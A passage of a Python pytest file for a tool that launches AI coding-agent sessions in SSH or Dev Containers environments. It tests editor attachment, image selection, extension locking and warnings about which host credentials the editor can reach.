            assert load_metadata(session.session_dir).attach == "ssh"
            assert "Dev Containers" not in capsys.readouterr().out
        finally:
            session.stop()

    def test_dev_containers_says_what_its_bridges_reach_before_the_editor_opens(self, monkeypatch, quiet_host,
                                                                                layout, workspace, capsys):
        from cactus import bridges, sshremote
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        order = []
        monkeypatch.setattr(sshremote, "start_container", lambda ws, config=None: order.append("ssh") or "c1")
        found = bridges.Exposure(agent_keys=[("this computer", "ED25519 jane@laptop")],
                                 git=[("github.com", "jane", "")])
        monkeypatch.setattr(bridges, "exposure", lambda editor, ws, hosts: order.append(("look", editor.attach)) or found)
        monkeypatch.setattr(session_module, "open_in_devcontainer",
                            lambda ws, editor, ws_hash: order.append(("open", editor.attach)) or (True, "opened"))
        session = make_session(Config(attach="dev-container"), workspace, layout, launch_ide=True)
        session.start()
        try:
            assert order == [("look", "dev-container"), ("open", "dev-container")]  # no SSH container either
            out = capsys.readouterr().out
            assert "ED25519 jane@laptop" in out and "git credential for github.com (jane)" in out
            notes = [json.loads(line) for line in layout.notifications.read_text().splitlines()]
            note = [n for n in notes if n["kind"] == "editor"][0]
            assert note["severity"] == "medium" and "Dev Containers" in note["title"]
            assert note["reasons"] == ["SSH agent (this computer): 1 key", "Git credentials: github.com"]
            assert "jane" not in json.dumps(note)  # a notification may leave the computer
            assert load_metadata(session.session_dir).attach == "dev-container"
            devcontainer = json.loads((workspace / ".devcontainer" / "devcontainer.json").read_text())
            assert not any(a.startswith("--name=") for a in devcontainer["runArgs"])
            assert any(m.endswith("/.devcontainer,type=bind,readonly") for m in devcontainer["mounts"])
            assert not (session.session_dir / "devcontainer").exists()
        finally:
            session.stop()

    def test_no_ide_starts_the_container_with_the_agents_cli_alone(self, monkeypatch, quiet_host, layout, workspace):
        """--ide none: the container and the agent's CLI; nothing of the editor's, even with it on this machine."""
        from cactus import sshremote
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        started = []
        monkeypatch.setattr(sshremote, "start_container", lambda ws, config=None: started.append(ws) or "c1")
        monkeypatch.setattr(session_module, "editor_version", lambda editor: ("1.99.0", "abc123"))
        monkeypatch.setattr(sshremote, "prepare_editor_server", lambda *a: pytest.fail("no editor server"))
        monkeypatch.setattr(sshremote, "ensure_editor_image", lambda *a: pytest.fail("no editor image"))
        monkeypatch.setattr(sshremote, "editor_has_extension", lambda editor: pytest.fail("no editor to ask"))
        session = make_session(Config(), workspace, layout, launch_ide=False)
        session.start()
        try:
            assert started == [workspace] and session.config.agent_cli is True
            assert json.loads(session._devcontainer_file().read_text())["image"] == "cactus-devcontainer-cli"
        finally:
            session.stop()

    def test_no_ide_starts_even_where_the_editor_s_ssh_entry_cannot_be_written(self, monkeypatch, quiet_host, layout,
                                                                              workspace, capsys):
        """WSL without the Windows side (a service, the platform machines' Web UI): with no editor, only a note."""
        from cactus import sshremote
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        monkeypatch.setattr(sshremote, "start_container", lambda ws, config=None: "c1")

        def no_windows(_key):
            raise sshremote.SSHRemoteError("cannot find your Windows home directory (USERPROFILE)")
        monkeypatch.setattr(sshremote, "ensure_ssh_config", no_windows)
        session = make_session(Config(), workspace, layout, launch_ide=False)
        session.start()
        try:
            assert session.container_id == "c1"
            assert "Note: no SSH entry for VS Code" in capsys.readouterr().out
        finally:
            session.stop()

    def test_the_container_starts_from_the_editors_image(self, monkeypatch, quiet_host, layout, workspace, capsys):
        """Its server and the session's extensions installed once (sshremote.ensure_editor_image)."""
        from cactus import sshremote
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        asked = []
        monkeypatch.setattr(sshremote, "ensure_editor_image", lambda tools, editor, extensions:
                            asked.append((tools, editor.key, extensions)) or ("cactus-devcontainer-vscode", "built"))
        session = make_session(Config(extensions=["hashicorp.terraform"]), workspace, layout, launch_ide=True)
        session.start()
        try:
            assert asked == [("cactus-devcontainer", "vscode",
                              ["anthropic.claude-code", "ms-vscode.live-server", "hashicorp.terraform"])]
            devcontainer = json.loads(session._devcontainer_file().read_text())
            assert devcontainer["image"] == "cactus-devcontainer-vscode"
        finally:
            session.stop()

    @pytest.mark.parametrize("case", ["build failed", "dev-container", "no editor"])
    def test_otherwise_the_tools_image(self, monkeypatch, quiet_host, layout, workspace, case):
        """A failed build is a warning; Dev Containers installs its own server; no editor here, no image of it."""
        from cactus import sshremote
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        if case == "build failed":
            monkeypatch.setattr(sshremote, "ensure_editor_image", lambda *a: (None, "Warning: no build"))
        else:
            monkeypatch.setattr(sshremote, "ensure_editor_image", lambda *a: pytest.fail("no editor image"))
        if case == "no editor":
            monkeypatch.setattr(session_module, "editor_version", lambda editor: (None, None))
        session = make_session(Config(attach="dev-container" if case == "dev-container" else None), workspace,
                               layout, launch_ide=case != "no editor")
        session.start()
        try:
            devcontainer = json.loads(session._devcontainer_file().read_text())
            # No editor: the agent runs from its CLI, baked into the image.
            assert devcontainer["image"] == ("cactus-devcontainer-cli" if case == "no editor" else "cactus-devcontainer")
        finally:
            session.stop()

    @pytest.mark.parametrize("locked", [True, False])
    def test_lock_installs_locks_the_servers_extensions(self, monkeypatch, quiet_host, layout, workspace, locked):
        """After cactus has installed the session's: nothing in the session adds or updates one."""
        from cactus import sshremote
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        order, settings_seen = [], []
        monkeypatch.setattr(sshremote, "prepare_editor_server", lambda c, editor, extensions, settings:
                            order.append("prepare") or settings_seen.append(settings) or "ready")
        monkeypatch.setattr(sshremote, "lock_extensions",
                            lambda container, editor: order.append(("lock", container, editor.key)) or "locked")
        session = make_session(Config(lock_installs=locked), workspace, layout, launch_ide=True)
        session.start()
        try:
            assert order == (["prepare", ("lock", "container-id", "vscode")] if locked else ["prepare"])
            assert ("extensions.autoUpdate" in settings_seen[0]) is locked
            if locked:
                assert settings_seen[0]["extensions.autoUpdate"] is False
        finally:
            session.stop()

    def test_with_no_editor_to_open_nothing_is_looked_at(self, monkeypatch, quiet_host, layout, workspace):
        """--ide none, and a remote session's instance: no editor opens, so no bridge is there to warn about."""
        from cactus import bridges
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        monkeypatch.setattr(bridges, "exposure", lambda *a: pytest.fail("looked at the host's credentials"))
        session = make_session(Config(attach="dev-container"), workspace, layout, launch_ide=False)
        session.start()
        session.stop()


def test_no_editor_attaches_the_ssh_way_unless_asked(tmp_path, layout):
    """A start with no editor (the Web UI, a schedule) on a dev-container config: cactus starts the container itself."""
    workspace = tmp_path / "ws"
    workspace.mkdir()
    config = Config(attach="dev-container")
    assert make_session(config, workspace, layout).editor.attach == "ssh"
    assert make_session(config, workspace, layout, launch_ide=True).editor.attach == "dev-container"
    asked = make_session(config, workspace, layout, options={"attach": "dev-container"})
    assert asked.editor.attach == "dev-container"  # --ide none,attach=dev-container: devcontainer up is the user's


def test_extra_context_reaches_the_agent(tmp_path, layout):
    """A remote session tells the agent where its replies go (remotehost.py), even with nothing else to say."""
    workspace = tmp_path / "ws"
    workspace.mkdir()
    session = make_session(Config._from_dict({"profiles": []}), workspace, layout)
    session.extra_context = ["", "## Your replies go to the user's phone"]
    session._write_managed()
    text = (layout.context_dir(session.session_id) / CONTEXT_FILE).read_text()
    assert text.startswith(f"# Session {session.session_id}") and "Your replies go to the user's phone" in text


def direct_credentials(access_key, minutes=60):
    """A direct profile's credentials as botocore resolves an SSO permission set: temporary, with an expiration."""
    from datetime import timedelta

    from botocore.credentials import RefreshableCredentials
    expiry = (datetime.now(timezone.utc) + timedelta(minutes=minutes)).isoformat()
    return RefreshableCredentials.create_from_metadata(
        {"access_key": access_key, "secret_key": "s" * 40, "token": "t" * 40, "expiry_time": expiry},
        refresh_using=lambda: None, method="sso")


